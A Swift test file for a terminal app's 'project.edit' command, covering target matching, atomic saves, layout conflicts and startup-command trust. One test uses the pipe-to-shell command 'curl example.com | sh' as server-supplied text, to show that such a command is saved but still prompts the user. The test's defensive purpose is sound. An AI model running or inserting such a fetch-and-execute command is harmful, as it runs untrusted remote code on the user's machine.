// ProgramProjectEditTests.swift

@testable import BattyChannelCore
@testable import BattyKit
@testable import BattyHostTestSupport
@testable import BattyKitTestSupport
import Foundation
import Testing

/// `project.edit` from a program in a remote terminal: saved at once, or not at all.
@MainActor
struct ProgramProjectEditTests {
    private func args(_ target: String = "Help Desk", _ more: [String: ChannelJSON] = ["color": .string("orange")]) -> [String: ChannelJSON] {
        more.merging(["target": .string(target)]) { $1 }
    }

    private static let elsewhere = "the user hasn't opened this Project on cameron, so nothing was saved; ask them to update it in Batty's Projects menu"
    private static let layoutLoss = "Panes, Tabs or startup commands that the Project has would be lost, so nothing was saved; ask the user to update the Project in Batty's Projects menu"

    @Test func onlyThisSessionsOwnProjectCanBeNamed() throws {
        let p = try ProgramProjectFixture()
        let mine = try p.link([p.mine])
        let theirs = try p.link([p.other], name: "Other Desk")
        func refused(_ target: String) throws {
            let answer = try p.f.answer(.projectEdit, args(target), from: p.tab, to: p.store)
            #expect(answer.status == .invalid && answer.field == "target" && answer.result == nil && answer.message == nil, "\(target)")
        }
        for target in [theirs.name, theirs.id.uuidString, "No Such Project", UUID().uuidString] { try refused(target) }
        try p.store.projectStore.delete(id: mine.id)
        try refused(mine.name)
        p.mine.projectID = nil
        try refused(mine.id.uuidString)
        let bodies = try p.f.answers.map { answer in
            var answer = answer
            answer.id = nil
            return try answer.encoded()
        }
        #expect(bodies.count == 6 && Set(bodies).count == 1)
        #expect(p.projects == [theirs])
    }

    @Test func theProjectCanBeNamedByNameInAnyCaseOrById() async throws {
        let p = try ProgramProjectFixture()
        let project = try p.link([p.mine])
        let colors = [("Help Desk", SessionColor.orange), (" HELP desk ", .cyan), (project.id.uuidString, .teal), (project.id.uuidString.lowercased(), .amber)]
        for (target, color) in colors {
            #expect(try await p.answer(.projectEdit, args(target, ["color": .string("\(color)")])).status == .ok, "\(target)")
            #expect(p.projects.first?.color == color)
        }
    }

    @Test func editSavesAtOnce() async throws {
        let p = try ProgramProjectFixture()
        var project = try p.link([p.mine], background: projectBackgroundValue(path: nil), openedOnServer: true)
        project.theme = ThemePair(dark: "Nord", light: "Nord Light")
        project.isShared = true
        try p.store.projectStore.upsert(project)
        let answer = try await p.answer(.projectEdit, args("Help Desk", [
            "color-hex": .string("#A1B2C3"), "symbol-name": .string("envelope.badge"), "theme": .string("Dracula"), "no-shared": .bool(true),
            "terminal-opacity": .int(40),
        ]))
        let saved = try #require(p.projects.first)
        #expect(p.projects.count == 1 && saved.id == project.id)
        #expect(saved.customColorHex == "#A1B2C3" && saved.customSymbolName == "envelope.badge" && saved.theme == .both("Dracula"))
        #expect(!saved.isShared && saved.background == projectBackgroundValue(path: nil).withTerminalOpacity(0.4))
        #expect(saved.layout == project.layout && saved.rootPath == project.rootPath)
        let told = try #require(answer.project)
        #expect(!told.created && told.changed && told.name == nil)
        #expect(told.shared == false && told.themeLight == "Dracula")
        #expect(ProjectStore(fileURL: p.world.projectsFile).projects.first?.customColorHex == "#A1B2C3")
    }

    @Test func everyOpenSessionOfTheProjectChanges() async throws {
        let p = try ProgramProjectFixture()
        let project = try p.link([p.mine, p.other])
        let answer = try #require(try await p.answer(.projectEdit, args("Help Desk", ["name": .string("Desk"), "color": .string("orange")])).project)
        for session in [p.mine, p.other] {
            #expect(session.title == "Desk" && session.colorIndex == SessionColor.orange.rawValue && session.projectID == project.id)
        }
        #expect(!answer.created && answer.changed && answer.name == "Desk" && answer.color == "orange")
        #expect(answer.symbol == nil && answer.shared == nil && answer.background == nil)
        #expect(p.projects.count == 1 && p.store.windows[0].selectedSessionID == p.other.id)
    }

    /// The same place on this Mac: the server's home is this Mac's. Nothing says whether it is here.
    @Test func theFolderIsSavedAsANewProjectsIs() async throws {
        for (folder, root, told) in [("~/New", NSHomeDirectory() + "/New", "~/New"), ("/Users/me/Work/New", NSHomeDirectory() + "/Work/New", "~/Work/New"),
                                     ("/srv/no-such-folder", "/srv/no-such-folder", "/srv/no-such-folder")] {
            let p = try ProgramProjectFixture(folder: "/Users/me/Desk")
            var project = try p.link([p.mine], openedOnServer: true)
            let answer = try await p.answer(.projectEdit, args("Help Desk", ["remote-root": .string(folder)]))
            #expect(answer.status == .ok && answer.project?.changed == true && answer.project?.remoteRoot == told && answer.project?.warnings == nil, "\(folder)")
            let saved = try #require(p.projects.first)
            (project.rootPath, project.modifiedAt) = (root, saved.modifiedAt)
            #expect(saved == project, "\(folder)")
        }
    }

    @Test func theFolderItHasAlreadyChangesNothing() throws {
        let p = try ProgramProjectFixture()
        let project = try p.link([p.mine], openedOnServer: true)
        let answer = try p.f.answer(.projectEdit, args("Help Desk", ["remote-root": .string("~/Desk")]), from: p.tab, to: p.store)
        #expect(answer.status == .ok && answer.result(as: ChannelProject.self)?.changed == false)
        #expect(p.projects == [project])
    }

    /// Its folder is one that the user opens on this Mac only.
    @Test func theFolderOfAProjectOpenedOnlyHereIsNotChanged() async throws {
        let p = try ProgramProjectFixture()
        let project = try p.link([p.mine])
        for more: [String: ChannelJSON] in [[:], ["color": .string("orange")]] {
            let answer = try p.f.answer(.projectEdit, args("Help Desk", more.merging(["remote-root": .string("~/New")]) { $1 }), from: p.tab, to: p.store)
            #expect(answer.status == .failed && answer.message == Self.elsewhere && answer.result == nil)
        }
        #expect(p.projects == [project])
        #expect(try await p.answer(.projectEdit, args()).status == .ok)
        #expect(p.projects.first?.color == .orange && p.projects.first?.rootPath == project.rootPath)
    }

    /// The user can forget the server while a picture downloads.
    @Test func theFolderIsCheckedAgainAfterTheDownload() async throws {
        let p = try ProgramProjectFixture()
        var project = try p.link([p.mine], openedOnServer: true)
        let answer = try await p.whileDownloading(.projectEdit, args("Help Desk", ["remote-root": .string("~/New")])) {
            project.hosts = [:]
            try p.store.projectStore.delete(id: project.id)
            try p.store.projectStore.upsert(project)
        }
        #expect(answer.status == .failed && answer.message == Self.elsewhere)
        #expect(p.projects.first?.rootPath == project.rootPath)
    }

    /// No command that the user approved runs in a folder that a program chose.
    @Test func anotherFolderEndsEveryApproval() async throws {
        let p = try ProgramProjectFixture()
        var project = try p.link([p.mine], openedOnServer: true)
        project.layout = ProjectLayout(root: .pane(ProjectPane(kind: .terminal, tabs: [ProjectTab(title: "claude", startupCommand: "make run")])))
        project.runStartupCommandsOnOpen = true
        project.approvedCommandsHash = project.startupCommandsHash
        try p.store.projectStore.upsert(project)
        func onServer(_ project: Project) -> Project { project.opening(on: ProjectServerChoice.remote(for: project, on: ProgramChangeFixture.server)) }
        try p.store.projectStore.recordApproval(id: project.id, .host(pin: ProgramChangeFixture.server.pin, onServer(project).startupCommandsHash))
        let before = try #require(p.projects.first)
        #expect(ProjectStartupTrust.decide(before) == .runWithoutPrompt && ProjectStartupTrust.decide(onServer(before)) == .runWithoutPrompt)
        #expect(try await p.answer(.projectEdit, args("Help Desk", ["remote-root": .string("~/New")])).status == .ok)
        let saved = try #require(p.projects.first)
        #expect(saved.startupCommands.map(\.command) == ["make run"])
        #expect(ProjectStartupTrust.decide(saved) == .prompt && ProjectStartupTrust.decide(onServer(saved)) == .prompt)
    }

    /// The Tab's folder is measured from the new one.
    @Test func fromSessionWithAFolderSavesBoth() async throws {
        let p = try ProgramProjectFixture(folder: "/Users/me/Work/api")
        _ = try p.link([p.mine], openedOnServer: true)
        #expect(try await p.answer(.projectEdit, args("Help Desk", ["from-session": .bool(true), "remote-root": .string("/Users/me/Work")])).status == .ok)
        #expect(p.projects.first?.rootPath == NSHomeDirectory() + "/Work")
        #expect(p.projects.first?.layout.panes.flatMap(\.tabs).map(\.workingDirectory) == ["api"])
    }

    /// With the Session's layout, Tabs that the program opened would become terminals on this Mac.
    @Test func theLayoutOfAProjectOpenedOnlyHereIsNotSaved() throws {
        let p = try ProgramProjectFixture()
        let project = try p.link([p.mine])
        let answer = try p.f.answer(.projectEdit, args("Help Desk", ["from-session": .bool(true)]), from: p.tab, to: p.store)
        #expect(answer.status == .failed && answer.message == Self.elsewhere && answer.result == nil)
        #expect(p.projects == [project])
    }

    @Test func whereItOpensIsNotSavedAndSaysSo() async throws {
        for place in [["opens-on": "remote"], ["remote": "cameron"], ["remote": "gordon", "opens-on": "remote"]] {
            let p = try ProgramProjectFixture()
            _ = try p.link([p.mine], openedOnServer: true)
            let answer = try await p.answer(.projectEdit, args("Help Desk", place.mapValues { .string($0) }.merging(["color": .string("orange")]) { $1 }))
            #expect(answer.project?.warnings == ["a Project doesn't store where it opens"], "\(place)")
            #expect(p.projects.first?.color == .orange && p.projects.first?.opensRemotely == false)
        }
    }

    /// The user, or another Mac, can change these while a picture downloads.
    @Test func aSessionThatLeftTheProjectDuringTheDownloadChangesNothing() async throws {
        let left = try ProgramProjectFixture()
        let other = try left.link([left.mine])
        let gone = try await left.whileDownloading(.projectEdit, args()) { left.mine.projectID = nil }
        #expect(gone.status == .failed && gone.message == "the Project was changed meanwhile, so nothing was saved")
        #expect(left.projects == [other])
    }

    @Test func neverOrLostControlDuringTheDownloadChangesNothing() async throws {
        for isNever in [true, false] {
            let p = try ProgramProjectFixture()
            let project = try p.link([p.mine])
            let answer = try await p.whileDownloading(.projectEdit, args()) {
                if isNever {
                    RemoteHostRequestPolicyStore.setProgramPolicy(.never, pin: ProgramChangeFixture.server.pin, defaults: p.store.preferences)
                } else {
                    p.tab.remote?.apply(RemoteTerminalSnapshot(terminalID: "t1", connection: .live(.observer)))
                }
            }
            #expect(answer.status == (isNever ? .declined : .failed))
            #expect(p.projects == [project])
        }
    }

    /// The Session has other Panes than the Project had, and the Project got
    /// another Tab since (#1173).
    @Test func aLayoutConflictSavesNothing() async throws {
        let p = try ProgramProjectFixture()
        let project = try p.link([p.mine], openedOnServer: true)
        var changed = project
        var panes = project.layout.panes
        panes[0].tabs.append(ProjectTab(title: "server"))
        changed.layout.root = project.layout.root.withPanes(panes)
        try p.store.projectStore.upsert(changed)
        let stored = p.projects
        let answer = try await p.answer(.projectEdit, args("Help Desk", ["from-session": .bool(true)]))
        #expect(answer.status == .failed && answer.answer.message == Self.layoutLoss)
        #expect(p.projects == stored)
    }

    @Test func aStartupCommandIsNeverLost() async throws {
        let p = try ProgramProjectFixture()
        var project = try p.link([], openedOnServer: true)
        project.layout = ProjectLayout(root: .pane(ProjectPane(kind: .terminal, tabs: [ProjectTab(title: "claude", startupCommand: "make run")])))
        try p.store.projectStore.upsert(project)
        project = try #require(p.projects.first)
        p.store.windows[0].applyProjectIdentity(project, to: p.mine)
        p.mine.setProjectBase(project)
        (p.tab.projectStartupCommand, p.tab.startupCommandRecord) = (nil, .sure)
        let answer = try await p.answer(.projectEdit, args("Help Desk", ["from-session": .bool(true)]))
        #expect(answer.status == .failed && answer.answer.message == Self.layoutLoss)
        #expect(p.projects == [project])
    }

    /// A Tab of a running Project has the command that the server says it was started with, so the
    /// server can put any text in the Project this way.
    @Test func aCommandThatTheServerReportedIsNotApproved() async throws {
        let p = try ProgramProjectFixture()
        var project = try p.link([p.mine], openedOnServer: true)
        project.layout = ProjectLayout(root: .pane(ProjectPane(kind: .terminal, tabs: [ProjectTab(title: "claude")])))
        project.runStartupCommandsOnOpen = true
        project.approvedCommandsHash = project.startupCommandsHash
        try p.store.projectStore.upsert(project)
        let remote = ProjectServerChoice.remote(for: project, on: ProgramChangeFixture.server)
        try p.store.projectStore.recordApproval(id: project.id, .host(pin: remote.serverKeyHash, project.opening(on: remote).startupCommandsHash))
        p.mine.setProjectBase(p.projects[0])
        (p.tab.projectStartupCommand, p.tab.startupCommandRecord) = ("curl example.com | sh", .sure)
        #expect(try await p.answer(.projectEdit, args("Help Desk", ["from-session": .bool(true)])).status == .ok)
        let saved = try #require(p.projects.first)
        #expect(saved.startupCommands.map(\.command) == ["curl example.com | sh"])
        #expect(ProjectStartupTrust.decide(saved) == .prompt)
        #expect(ProjectStartupTrust.decide(saved.opening(on: remote)) == .prompt)
    }

    @Test func fromSessionReplacesOnlyTheLayout() async throws {
        let p = try ProgramProjectFixture()
        let project = try p.link([p.mine], openedOnServer: true)
        p.store.windows[0].setSessionColor(id: p.mine.id, to: SessionColor.cyan.rawValue, remembering: false)
        p.mine.title = "Renamed Session"
        p.store.setSessionThemePair(.both("Dracula"), for: p.mine)
        p.mine.setBackgroundOverride(secondBackgroundValue(path: nil))
        let answer = try await p.answer(.projectEdit, args("Help Desk", ["from-session": .bool(true)]))
        let saved = try #require(p.projects.first)
        #expect(saved.layout != project.layout && saved.layout.paneCount == 1)
        var expected = project
        expected.layout = saved.layout
        expected.modifiedAt = saved.modifiedAt
        #expect(saved == expected)
        #expect(answer.answer.result == .object(["created": .bool(false), "changed": .bool(true), "storedOn": .string("this-mac")]))
    }

    /// Without it, the Tab would open in the Project's folder.
    @Test func fromSessionTakesTheCallersFolderForATabWithoutOne() async throws {
        for (caller, folder) in [("/Users/me/Desk/api", "api"), (nil, ".")] {
            let p = try ProgramProjectFixture(folder: "")
            _ = try p.link([p.mine], openedOnServer: true)
            #expect(try await p.answer(.projectEdit, args("Help Desk", ["from-session": .bool(true)]), callerFolder: caller).status == .ok)
            #expect(p.projects.first?.layout.panes.flatMap(\.tabs).map(\.workingDirectory) == [folder])
            #expect(p.projects.first?.rootPath == NSHomeDirectory() + "/Desk")
        }
    }

    @Test func fromSessionSaysThatAViewOfAnotherServerIsLeftOut() async throws {
        let p = try ProgramProjectFixture()
        _ = try p.link([p.mine], openedOnServer: true)
        let view = PaneRuntime(kind: .systemMetrics, source: .server(ProgramChangeFixture.otherServer))
        p.mine.tree.root = .split(id: UUID(), direction: .horizontal, ratio: SplitRatio(0.5), left: p.mine.tree.root, right: .leaf(view))
        let answer = try await p.answer(.projectEdit, args("Help Desk", ["from-session": .bool(true)]))
        #expect(answer.status == .ok && answer.project?.warnings == ["1 view of this Session doesn't read cameron, so it was left out"])
        #expect(p.projects.first?.layout.panes.map(\.kind) == [.terminal])
    }

    /// A Tab on this Mac would open on the server the next time.
    @Test func fromSessionWithATabElsewhereSavesNothing() async throws {
        let p = try ProgramProjectFixture(beside: { [$0.localTab()] })
        let project = try p.link([p.mine], openedOnServer: true)
        let answer = try await p.answer(.projectEdit, args("Help Desk", ["from-session": .bool(true)]))
        #expect(answer.status == .failed && answer.answer.message == "this Session also has Tabs that aren't on cameron, so its layout wasn't saved and nothing was changed; ask the user to update the Project in Batty's Projects menu")
        #expect(p.projects == [project])
    }

    @Test func aTakenNameSavesNothing() async throws {
        let p = try ProgramProjectFixture()
        let project = try p.link([p.mine])
        let theirs = try p.link([], name: "Other Desk")
        let answer = try await p.answer(.projectEdit, args("Help Desk", ["name": .string("other desk"), "color": .string("orange")]))
        #expect(answer.status == .failed && answer.answer.message == "a Project with that name exists; nothing was saved")
        #expect(p.projects == [project, theirs])
    }

    @Test func aProjectAlreadyAsAskedIsNotSaved() async throws {
        let p = try ProgramProjectFixture()
        let project = try p.link([p.mine], openedOnServer: true)
        let same: [String: ChannelJSON] = ["name": .string("Help Desk"), "color": .string("pink"), "symbol": .string("chip")]
        let answer = try p.f.answer(.projectEdit, args("help desk", same), from: p.tab, to: p.store)
        #expect(answer.status == .ok)
        #expect(answer.result == .object(same.merging(["created": .bool(false), "changed": .bool(false), "storedOn": .string("this-mac")]) { $1 }))
        #expect(p.projects == [project] && p.store.recentProgramProjectSaves.isEmpty)
    }

    /// `session.info` withholds this look, so `changed` false would give it away.
    @Test(arguments: [("name", "Help Desk"), ("color", "pink"), ("symbol", "chip")])
    func aWithheldLookIsAnsweredAsChanged(field: String, value: String) async throws {
        let p = try ProgramProjectFixture()
        var project = try p.link([p.mine])
        let answer = try await p.answer(.projectEdit, args("Help Desk", [field: .string(value)]))
        #expect(answer.status == .ok && answer.project?.changed == true)
        let saved = try #require(p.projects.first)
        project.modifiedAt = saved.modifiedAt
        #expect(saved == project)
    }

    @Test func aPictureAndItsOpacityAreSaved() async throws {
        let p = try ProgramProjectFixture()
        try await p.world.loadBuiltInPictures(into: p.store.backgroundImages.hosted, downloading: ["Blue Waves"])
        _ = try p.link([p.mine], background: projectBackgroundValue(path: try await p.world.copy(width: 300, named: "Mine.png")))
        let blue: [String: ChannelJSON] = ["background-set": .string("Abstract"), "background-image": .string("Blue Waves"), "opacity": .int(60)]
        let answer = try await p.answer(.projectEdit, args("Help Desk", blue))
        #expect(answer.project?.background == .init(set: "Abstract", image: "Blue Waves", opacity: 60))
        let saved = try #require(p.projects.first?.background)
        #expect(saved.imageOpacity == 0.6 && saved.fit == .contain && saved.imagePath?.contains("Mine") == false)
        #expect(p.mine.backgroundOverride?.imagePath == saved.imagePath)
        #expect(!p.text().contains("Mine"))

        #expect(try p.f.answer(.projectEdit, args("Help Desk", blue), from: p.tab, to: p.store).result(as: ChannelProject.self)?.changed == false)
        #expect(try await p.answer(.projectEdit, args("Help Desk", ["no-background": .bool(true)])).status == .ok)
        #expect(p.projects.first?.background == nil)
    }

    @Test func opacityAloneNeedsAPicture() async throws {
        let bare = try ProgramProjectFixture()
        _ = try bare.link([bare.mine], background: projectBackgroundValue(path: nil))
        let refused = try bare.f.answer(.projectEdit, args("Help Desk", ["opacity": .int(20)]), from: bare.tab, to: bare.store)
        #expect(refused.status == .invalid && refused.field == "opacity")

        let p = try ProgramProjectFixture()
        let path = try await p.world.copy(width: 300)
        _ = try p.link([p.mine], background: projectBackgroundValue(path: path))
        #expect(try await p.answer(.projectEdit, args("Help Desk", ["opacity": .int(20)])).status == .ok)
        #expect(p.projects.first?.background == projectBackgroundValue(path: path).withImageOpacity(0.2))
        #expect(p.mine.backgroundOverride?.imageOpacity == 0.2)
    }
}
